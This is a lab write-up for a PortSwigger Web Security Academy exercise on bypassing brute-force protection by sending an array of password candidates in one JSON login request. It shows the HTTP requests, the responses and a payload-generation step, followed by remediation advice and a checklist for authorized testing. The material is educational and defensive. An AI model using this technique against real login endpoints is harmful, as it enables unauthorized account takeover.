# Lab: Broken Brute-Force Protection, Multiple Credentials per Request

**Difficulty:** Expert  
**Category:** Authentication Failures / Brute-Force Protection  
**Target:** PortSwigger Web Security Academy  
**Victim Username:** `carlos`  
**Endpoint:** `POST /login`

## 1. Vulnerability Overview

This lab demonstrates a logic flaw in brute-force protection where the application accepts multiple password candidates within a single login request.

Normally, a login endpoint expects a single password string:

```json
{
    "username": "carlos",
    "password": "somepassword"
}
```

However, the application also accepts a JSON array containing multiple passwords:

```json
{
    "username": "carlos",
    "password": [
        "password1",
        "password2",
        "password3"
    ]
}
```

The application processes multiple password candidates within one HTTP request.

This creates a potential bypass when brute-force protection counts HTTP requests instead of individual password verification attempts.

As a result, an attacker can test multiple passwords while generating only one login request.

## 2. Initial Request Analysis

First, I captured a normal login request using Caido.

**Original request:**

```http
POST /login HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/json
Cookie: session=SESSION-ID

{"username":"administrator","password":"admin"}
```

The original request contained a single username and password.

For this lab, I changed the username to the victim account:

```json
{
    "username": "carlos",
    "password": "wrongpassword"
}
```

The objective was to investigate whether the application accepted unexpected data types in the password field.

## 3. Source and Sink Identification

### Input Source

The login endpoint accepts JSON data through:

- `username`
- `password`

The password field is the interesting input because it normally contains a string but may also accept an array.

### Security-Sensitive Operation

The application uses the supplied credentials during authentication.

The password array is processed by the application's authentication logic.

**Important:** This is a black-box observation. The application's internal source code was not available, so the exact implementation of its password-processing logic could not be inspected.

## 4. Testing the Password Array

I replaced the password string with a JSON array containing three invalid candidates.

**Modified request body:**

```json
{
    "username": "carlos",
    "password": [
        "wrongpassword1",
        "wrongpassword2",
        "wrongpassword3"
    ]
}
```

### Observed Response

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

Response body:

```html
<p class=is-warning>Invalid username or password.</p>
```

### Analysis

The server returned the normal login page with an authentication failure message.

There was no JSON parsing error or obvious input-type rejection.

However, the HTTP 200 response alone did not prove successful array processing. A successful test with the complete candidate list was still required.

## 5. Exploitation — Multiple Passwords in One Request

After confirming the request structure, I prepared the candidate password list provided by PortSwigger.

The list contained 100 password candidates.

Instead of sending 100 separate HTTP requests, I placed all candidates inside a single JSON password array.

### Preparing the Payload

I used the following Bash helper script:

**[02.2-generate_payloads.sh](./02.2-generate_payloads.sh)**

Usage:

```bash
chmod +x 02.2-generate_payloads.sh

./02.2-generate_payloads.sh pass.txt
```

The script reads passwords from `pass.txt` and generates:

```text
pass_formatted.txt
```

The generated entries can be copied directly into the password array.

### Final Request Structure

```http
POST /login HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/json
Cookie: session=SESSION-ID

{
    "username": "carlos",
    "password": [
        "123456",
        "password",
        "12345678",
        "12345",
        "... remaining candidates ..."
    ]
}
```

The actual request contained all 100 password candidates.

Only one HTTP request was sent.

**Important:** Ensure that the outgoing `Content-Length` matches the modified request body. Caido should handle the updated length when transmitting the request.

## 6. Successful Response Analysis

The server returned:

```http
HTTP/1.1 302 Found
Location: /my-account?id=carlos
Set-Cookie: session=NEW-AUTHENTICATED-SESSION; Secure; HttpOnly; SameSite=None
Content-Length: 0
```

### Why This Matters

**HTTP 302 Found**

The application redirected the client after successful authentication.

**Location Header**

```http
Location: /my-account?id=carlos
```

This identified the authenticated account page.

**Set-Cookie Header**

The server issued a new authenticated session cookie.

The previous unauthenticated session was no longer needed for the authenticated request.

The session value should be redacted when saving evidence in a public repository.

## 7. Account Access Validation

After receiving the authenticated session cookie, I followed the redirect.

**Request:**

```http
GET /my-account?id=carlos HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=NEW-AUTHENTICATED-SESSION
```

### Observed Response

```html
<h4>Congratulations, you solved the lab!</h4>

<h1>My Account</h1>

<p>Your username is: carlos</p>
```

The account page confirmed that I had successfully authenticated as Carlos.

The lab status also changed to:

```text
LAB Solved
```

This confirmed successful exploitation.

**Note:** The observed response confirms that one of the supplied password candidates was accepted. It does not independently identify which individual password matched.

## 8. Vulnerable Logic Analysis

The important weakness is the mismatch between input validation and brute-force protection.

### Normal Behaviour

A conventional login request contains one password:

```json
{
    "username": "carlos",
    "password": "password1"
}
```

Testing four passwords normally requires four separate requests:

```text
Request 1 → Password 1
Request 2 → Password 2
Request 3 → Password 3
Request 4 → Password 4
```

### Vulnerable Behaviour

The application accepted multiple password candidates in one request:

```json
{
    "username": "carlos",
    "password": [
        "password1",
        "password2",
        "password3",
        "password4"
    ]
}
```

The application processed the candidates within the same request.

If brute-force protection accounts for HTTP requests without accounting for individual password verification attempts, this behaviour can bypass the intended protection.

### The Core Logic Flaw

The protection was not effectively limiting the number of credential attempts performed through a single HTTP request.

The vulnerability is therefore not simply the absence of rate limiting.

It is the failure to enforce the expected input structure and properly account for authentication attempts.

## 9. Impact

Successful exploitation may allow an attacker to:

- Bypass request-based brute-force protection.
- Test multiple passwords against a single account.
- Reduce the number of HTTP requests required for credential guessing.
- Potentially gain unauthorized account access if a valid password is included in the candidate list.

The practical impact depends on the application's authentication implementation and other defensive controls.

## 10. Remediation

### 1. Enforce Strict Input Validation

The application should require the password field to be a string.

Unexpected arrays or other data types should be rejected.

### 2. Account for Every Authentication Attempt

Rate limiting should account for each password verification attempt, not merely the number of incoming HTTP requests.

### 3. Implement Progressive Delays

Introduce increasing delays after repeated unsuccessful authentication attempts.

Avoid relying exclusively on account lockouts because attackers could deliberately lock legitimate users out of their accounts, creating a denial-of-service risk.

### 4. Monitor Suspicious Authentication Behaviour

Monitor unusual request structures, repeated credential attempts, and abnormal authentication patterns.

## 11. Real-World Testing Checklist

During an authorized penetration test:

- [ ] Capture and inspect the normal login request.
- [ ] Identify the expected data type of the password field.
- [ ] Test whether unexpected JSON data types are accepted.
- [ ] Check whether an array of password candidates is processed.
- [ ] Determine whether rate limiting accounts for individual credential attempts.
- [ ] Inspect HTTP status codes and redirect behaviour.
- [ ] Verify successful authentication using the newly issued session.
- [ ] Document the impact and recommend server-side validation.

Only perform these checks against systems where testing is explicitly authorized.

## 12. Key Learning Points

1. A login endpoint should strictly validate the expected structure of authentication data.
2. A single HTTP request may contain multiple authentication attempts.
3. Request-based rate limiting is insufficient when the application processes multiple credentials within one request.
4. HTTP 200 does not necessarily indicate successful authentication.
5. HTTP 302 followed by an authenticated account page provides stronger evidence of successful login.
6. Always validate authentication using the newly issued session cookie.

## 13. Related Files and References

### Helper Script

- [02.2-generate_payloads.sh](./02.2-generate_payloads.sh) — Converts a password list into JSON-compatible string entries.

### Previous Helper Script

- [01.1-generate_payloads.sh](https://github.com/raselhossain79/OWASP-TOP-10-Web-security/blob/main/lab-reports/12-authentication-failures/02-Rate-limit%20%26%20lockout%20bypass%20attacks/01.1-generate_payloads.sh) — Previous payload-generation helper.

### Official Lab

- [PortSwigger — Broken brute-force protection, multiple credentials per request](https://portswigger.net/web-security/authentication/password-based/lab-broken-brute-force-protection-multiple-credentials-per-request)

---

**Final Takeaway:**

Brute-force protection must account for actual authentication attempts, not just HTTP requests. Accepting multiple password candidates within a single request can undermine request-based rate limiting and potentially lead to account compromise.
